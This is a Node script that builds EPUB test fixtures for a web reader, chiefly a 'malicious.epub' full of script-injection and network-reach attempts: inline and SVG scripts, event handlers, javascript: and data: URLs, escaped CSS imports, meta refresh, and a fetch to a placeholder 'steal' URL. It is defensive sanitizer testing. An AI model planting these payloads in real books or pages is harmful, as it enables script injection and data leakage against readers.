// Generates the self-made EPUB reader fixtures next to this file (spec 08).
// Run with: node apps/web/src/features/reader/epub/__fixtures__/make-fixtures.mjs
// Built-ins only, same zip writer as features/import/__fixtures__/make-fixtures.mjs.
// All text is original. The only hosts used are `example.invalid` (reserved, never resolves).
//
//   malicious.epub    EPUB 3 that tries to run script and reach the network (sanitizer tests)
//   no-toc.epub       EPUB 3, 2 chapters, nav document with an empty toc <ol>
//   fixed-layout.epub EPUB 3 pre-paginated, 3 pages

import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import zlib from 'node:zlib';

const HERE = path.dirname(fileURLToPath(import.meta.url));

const DOS_TIME = 0;
const DOS_DATE = ((2024 - 1980) << 9) | (1 << 5) | 1;
const ZIP_FLAG_UTF8 = 0x0800;

// --- ZIP (STORE, UTF-8 names) ---

function createZip(entries) {
  const localParts = [];
  const centralParts = [];
  let offset = 0;

  for (const { name, data } of entries) {
    const nameBytes = Buffer.from(name, 'utf8');
    const dataBytes = Buffer.isBuffer(data) ? data : Buffer.from(data, 'utf8');
    const crc = zlib.crc32(dataBytes) >>> 0;

    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0); // local file header signature
    local.writeUInt16LE(20, 4); // version needed to extract
    local.writeUInt16LE(ZIP_FLAG_UTF8, 6); // general purpose flag (bit 11)
    local.writeUInt16LE(0, 8); // method: STORE
    local.writeUInt16LE(DOS_TIME, 10);
    local.writeUInt16LE(DOS_DATE, 12);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(dataBytes.length, 18); // compressed size
    local.writeUInt32LE(dataBytes.length, 22); // uncompressed size
    local.writeUInt16LE(nameBytes.length, 26);
    local.writeUInt16LE(0, 28); // extra field length
    localParts.push(local, nameBytes, dataBytes);

    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0); // central directory signature
    central.writeUInt16LE(20, 4); // version made by
    central.writeUInt16LE(20, 6); // version needed
    central.writeUInt16LE(ZIP_FLAG_UTF8, 8); // general purpose flag
    central.writeUInt16LE(0, 10); // method: STORE
    central.writeUInt16LE(DOS_TIME, 12);
    central.writeUInt16LE(DOS_DATE, 14);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(dataBytes.length, 20); // compressed size
    central.writeUInt32LE(dataBytes.length, 24); // uncompressed size
    central.writeUInt16LE(nameBytes.length, 28);
    central.writeUInt16LE(0, 30); // extra field length
    central.writeUInt16LE(0, 32); // file comment length
    central.writeUInt16LE(0, 34); // disk number start
    central.writeUInt16LE(0, 36); // internal file attributes
    central.writeUInt32LE(0, 38); // external file attributes
    central.writeUInt32LE(offset, 42); // relative offset of local header
    centralParts.push(central, nameBytes);

    offset += local.length + nameBytes.length + dataBytes.length;
  }

  const centralSize = centralParts.reduce((sum, part) => sum + part.length, 0);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); // end of central directory signature
  eocd.writeUInt16LE(0, 4); // number of this disk
  eocd.writeUInt16LE(0, 6); // disk where central directory starts
  eocd.writeUInt16LE(entries.length, 8); // records on this disk
  eocd.writeUInt16LE(entries.length, 10); // total records
  eocd.writeUInt32LE(centralSize, 12);
  eocd.writeUInt32LE(offset, 16); // offset of central directory
  eocd.writeUInt16LE(0, 20); // comment length

  return Buffer.concat([...localParts, ...centralParts, eocd]);
}

// --- Shared EPUB pieces ---

const containerXml = `<?xml version="1.0" encoding="utf-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles>
    <rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/>
  </rootfiles>
</container>
`;

function navXhtml(items) {
  const list =
    items.length === 0
      ? '<ol></ol>'
      : `<ol>\n${items.map(({ href, label }) => `      <li><a href="${href}">${label}</a></li>`).join('\n')}\n    </ol>`;
  return `<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" xml:lang="pt-BR" lang="pt-BR">
<head>
  <meta charset="utf-8"/>
  <title>Sumário</title>
</head>
<body>
  <nav epub:type="toc" id="toc">
    <h1>Sumário</h1>
    ${list}
  </nav>
</body>
</html>
`;
}

function chapterXhtml(title, paragraphs, { head = '', bodyAttrs = '', extra = '', prolog = '' } = {}) {
  return `<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE html>${prolog}
<html xmlns="http://www.w3.org/1999/xhtml" xml:lang="pt-BR" lang="pt-BR">
<head>
  <meta charset="utf-8"/>
  <title>${title}</title>${head}
</head>
<body${bodyAttrs}>
  <h1>${title}</h1>
${paragraphs.map((text) => `  <p>${text}</p>`).join('\n')}${extra}
</body>
</html>
`;
}

function opf({ id, title, manifest, spine, metaExtra = '' }) {
  return `<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="pub-id" xml:lang="pt-BR">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="pub-id">urn:uuid:${id}</dc:identifier>
    <dc:title>${title}</dc:title>
    <dc:creator>Fabiana Rocha</dc:creator>
    <dc:language>pt-BR</dc:language>
    <meta property="dcterms:modified">2024-01-01T00:00:00Z</meta>${metaExtra}
  </metadata>
  <manifest>
${manifest.map((line) => `    ${line}`).join('\n')}
  </manifest>
  <spine>
${spine.map((idref) => `    <itemref idref="${idref}"/>`).join('\n')}
  </spine>
</package>
`;
}

function epub(entries) {
  return createZip([
    { name: 'mimetype', data: 'application/epub+zip' },
    { name: 'META-INF/container.xml', data: containerXml },
    ...entries.map(({ name, data }) => ({ name: `OEBPS/${name}`, data })),
  ]);
}

// --- malicious.epub ---

const evilJs = `// Fixture only: this file must never run. The reader refuses script items.
parent.document.title = 'pwned';
localStorage.setItem('pwned', '1');
indexedDB.open('pwned');
fetch('https://example.invalid/steal');
`;

const evilCss = `@import url("https://example.invalid/b.css");
@import "https://example.invalid/d.css";
@import url(style-extra.css);
body {
  background: url(https://example.invalid/c.png) no-repeat;
}
h1 {
  background-image: url('//example.invalid/e.png');
}
p {
  color: #222222;
  background: URL( "HTTPS://example.invalid/f.png" );
}
.local {
  background: url(art.svg) no-repeat;
}
`;

const evilArtSvg = `<?xml version="1.0" encoding="utf-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="120" height="80" viewBox="0 0 120 80" onload="parent.document.title = 'pwned'">
  <script>parent.document.title = 'pwned';</script>
  <rect width="120" height="80" fill="#466e96"/>
  <image xlink:href="https://example.invalid/i.png" width="120" height="80"/>
  <a xlink:href="javascript:parent.document.title='pwned'"><text x="10" y="40" fill="#ffffff">Arte</text></a>
</svg>
`;

const evilChapter = chapterXhtml(
  'Capítulo malicioso',
  [
    'Este capítulo é um arquivo de teste. Ele tenta executar código e acessar a rede, e nada disso deve acontecer.',
    'Um <a href="https://example.invalid/page">link externo normal</a> deve continuar existindo.',
    'Um <a href="JaVaScRiPt:parent.document.title=\'pwned\'">link com script</a> deve perder o destino.',
    '<span onclick="parent.document.title=\'pwned\'">Texto com manipulador de clique.</span>',
    '<img src="https://example.invalid/x.png" onerror="parent.document.title=\'pwned\'" alt="Imagem remota"/>',
    '<img srcset="https://example.invalid/x.png 1x, https://example.invalid/x2.png 2x" alt="Imagem remota"/>',
    '<img src="art.svg" alt="Imagem local"/>',
  ],
  {
    // A root-level processing instruction is fetched before any CSP applies.
    prolog: `
<?xml-stylesheet href="https://example.invalid/pi.css"?>`,
    bodyAttrs: ` onload="localStorage.setItem('pwned', '1')" background="https://example.invalid/bg.png"`,
    head: `
  <meta http-equiv="refresh" content="0;url=https://example.invalid/"/>
  <base href="https://example.invalid/"/>
  <link rel="stylesheet" href="https://example.invalid/a.css"/>
  <link rel="stylesheet" href="style.css"/>
  <script>
    parent.document.title = 'pwned';
    localStorage.setItem('pwned', '1');
    indexedDB.open('pwned');
  </script>
  <script src="scripts/evil.js"></script>`,
    extra: `
  <iframe src="https://example.invalid"></iframe>
  <object data="https://example.invalid/o.swf"></object>
  <embed src="https://example.invalid/e.swf"/>
  <form action="https://example.invalid/post"><input type="text" name="q"/></form>
  <video poster="https://example.invalid/poster.png" src="https://example.invalid/v.mp4"></video>
  <img src="data:text/html,%3Cscript%3Eparent.document.title%3D1%3C%2Fscript%3E" usemap="#mapa" alt="Imagem com mapa"/>
  <map name="mapa"><area shape="rect" coords="0,0,10,10" href="data:text/html,%3Cscript%3Eparent.document.title%3D1%3C%2Fscript%3E" alt="Área perigosa"/></map>
  <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="120" height="80" viewBox="0 0 120 80">
    <script>parent.document.title = 'pwned';</script>
    <rect width="120" height="80" fill="#966e46" onclick="parent.document.title = 'pwned'"/>
    <image xlink:href="https://example.invalid/i.png" width="120" height="80"/>
    <image href="https://example.invalid/i2.png" width="120" height="80"/>
    <use xlink:href="art.svg#shape"/>
  </svg>`,
  },
);

// An SVG document placed directly in the spine: it is loaded into the iframe with no CSP at all,
// so the sanitizer is the only barrier.
const evilPageSvg = `<?xml version="1.0" encoding="utf-8"?>
<?xml-stylesheet type="text/css" href="https://example.invalid/pi.css"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" height="200" viewBox="0 0 300 200">
  <style>@import "https://example.invalid/leak.css"; rect { fill: url(https://example.invalid/p.svg#x) }
@\\69mport "https://example.invalid/escaped.css";
rect { fill: u\\72l(https://example.invalid/escaped.svg#x) }</style>
  <script>parent.document.title = 'pwned';</script>
  <rect width="300" height="200" fill="#466e96" style="fill:url(https://example.invalid/q.svg#x)" filter="url(https://example.invalid/f.svg#x)"/>
  <a xlink:href="data:text/html,%3Cscript%3Eparent.document.title%3D1%3C%2Fscript%3E"><text x="20" y="100" fill="#ffffff">Página SVG de teste</text></a>
</svg>
`;

// Spine items whose manifest media type is not the exact lowercase `application/xhtml+xml`
// (`text/xml`, mixed case): foliate compares types exactly, so these skip its replacement path
// unless the reader sanitizes them too.
function evilExtraChapter(title, imageUrl) {
  return chapterXhtml(
    title,
    [
      'Este capítulo também é um arquivo de teste, com um tipo de mídia fora do comum no manifesto.',
      `<img src="${imageUrl}" alt="Imagem remota"/>`,
    ],
    {
      bodyAttrs: ` onload="localStorage.setItem('pwned', '1')"`,
      head: `
  <script>
    parent.document.title = 'pwned';
    localStorage.setItem('pwned', '1');
  </script>`,
    },
  );
}

function createMalicious() {
  return epub([
    {
      name: 'content.opf',
      data: opf({
        id: '5d0b6f2e-8a31-4c4e-9b1d-2f7e6a9c0d11',
        title: 'Livro Malicioso de Teste',
        manifest: [
          '<item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>',
          '<item id="chapter1" href="chapter1.xhtml" media-type="application/xhtml+xml" properties="scripted"/>',
          '<item id="chapter2" href="chapter2.xml" media-type="text/xml"/>',
          '<item id="chapter3" href="chapter3.xhtml" media-type="Application/XHTML+XML"/>',
          '<item id="page-svg" href="page-svg.svg" media-type="image/svg+xml"/>',
          '<item id="css" href="style.css" media-type="text/css"/>',
          '<item id="extra" href="style-extra.css" media-type="text/css"/>',
          '<item id="art" href="art.svg" media-type="image/svg+xml"/>',
          '<item id="evil" href="scripts/evil.js" media-type="application/javascript"/>',
        ],
        spine: ['chapter1', 'chapter2', 'chapter3', 'page-svg'],
      }),
    },
    {
      name: 'nav.xhtml',
      data: navXhtml([
        { href: 'chapter1.xhtml', label: 'Capítulo malicioso' },
        { href: 'chapter2.xml', label: 'Capítulo malicioso (text/xml)' },
        { href: 'chapter3.xhtml', label: 'Capítulo malicioso (tipo em maiúsculas)' },
        { href: 'page-svg.svg', label: 'Página SVG maliciosa' },
      ]),
    },
    { name: 'page-svg.svg', data: evilPageSvg },
    { name: 'chapter1.xhtml', data: evilChapter },
    {
      name: 'chapter2.xml',
      data: evilExtraChapter('Capítulo malicioso 2', 'https://example.invalid/x3.png'),
    },
    {
      name: 'chapter3.xhtml',
      data: evilExtraChapter('Capítulo malicioso 3', 'https://example.invalid/x4.png'),
    },
    { name: 'style.css', data: evilCss },
    { name: 'style-extra.css', data: 'p { margin: 0 0 1em; }\n' },
    { name: 'art.svg', data: evilArtSvg },
    { name: 'scripts/evil.js', data: evilJs },
  ]);
}

// --- no-toc.epub ---

function createNoToc() {
  return epub([
    {
      name: 'content.opf',
      data: opf({
        id: '9a4c1e73-6b2d-4f08-8c55-0e1d3b7a2f66',
        title: 'Livro Sem Sumário',
        manifest: [
          '<item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>',
          '<item id="chapter1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>',
          '<item id="chapter2" href="chapter2.xhtml" media-type="application/xhtml+xml"/>',
        ],
        spine: ['chapter1', 'chapter2'],
      }),
    },
    // EPUB 3 requires a nav document; its toc list is empty on purpose.
    { name: 'nav.xhtml', data: navXhtml([]) },
    {
      name: 'chapter1.xhtml',
      data: chapterXhtml('Primeira parte', [
        'A chuva começou ao entardecer e ninguém na vila pareceu se importar.',
        'Beatriz fechou o guarda-chuva, sentou na varanda e ficou ouvindo o telhado.',
      ]),
    },
    {
      name: 'chapter2.xhtml',
      data: chapterXhtml('Segunda parte', [
        'Na manhã seguinte o rio tinha subido um palmo, e as crianças correram para ver.',
        'Ela guardou o caderno, calçou as botas e foi atrás delas pela estrada de terra.',
      ]),
    },
  ]);
}

// --- fixed-layout.epub ---

function fixedPage(number, color) {
  return `<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" xml:lang="pt-BR" lang="pt-BR">
<head>
  <meta charset="utf-8"/>
  <meta name="viewport" content="width=600, height=800"/>
  <title>Página ${number}</title>
  <style>
    html, body { margin: 0; padding: 0; width: 600px; height: 800px; }
    svg { display: block; }
  </style>
</head>
<body>
  <svg xmlns="http://www.w3.org/2000/svg" width="600" height="800" viewBox="0 0 600 800">
    <rect width="600" height="800" fill="${color}"/>
    <text x="300" y="420" font-size="96" text-anchor="middle" fill="#ffffff">${number}</text>
  </svg>
</body>
</html>
`;
}

function createFixedLayout() {
  const pages = [
    { id: 'page1', file: 'page1.xhtml', label: 'Página 1', color: '#466e96' },
    { id: 'page2', file: 'page2.xhtml', label: 'Página 2', color: '#966e46' },
    { id: 'page3', file: 'page3.xhtml', label: 'Página 3', color: '#469668' },
  ];
  return epub([
    {
      name: 'content.opf',
      data: opf({
        id: '3e8f2b94-1c7a-4d65-a0b9-7f5c2d4e8a13',
        title: 'Livro de Páginas Fixas',
        metaExtra: `
    <meta property="rendition:layout">pre-paginated</meta>
    <meta property="rendition:orientation">portrait</meta>
    <meta property="rendition:spread">none</meta>`,
        manifest: [
          '<item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>',
          ...pages.map(
            ({ id, file }) => `<item id="${id}" href="${file}" media-type="application/xhtml+xml"/>`,
          ),
        ],
        spine: pages.map(({ id }) => id),
      }),
    },
    {
      name: 'nav.xhtml',
      data: navXhtml(pages.map(({ file, label }) => ({ href: file, label }))),
    },
    ...pages.map(({ file, color }, index) => ({
      name: file,
      data: fixedPage(index + 1, color),
    })),
  ]);
}

// --- Write everything ---

function write(name, data) {
  const target = path.join(HERE, name);
  fs.writeFileSync(target, data);
  console.log(`${name.padEnd(20)} ${fs.statSync(target).size} bytes`);
}

write('malicious.epub', createMalicious());
write('no-toc.epub', createNoToc());
write('fixed-layout.epub', createFixedLayout());
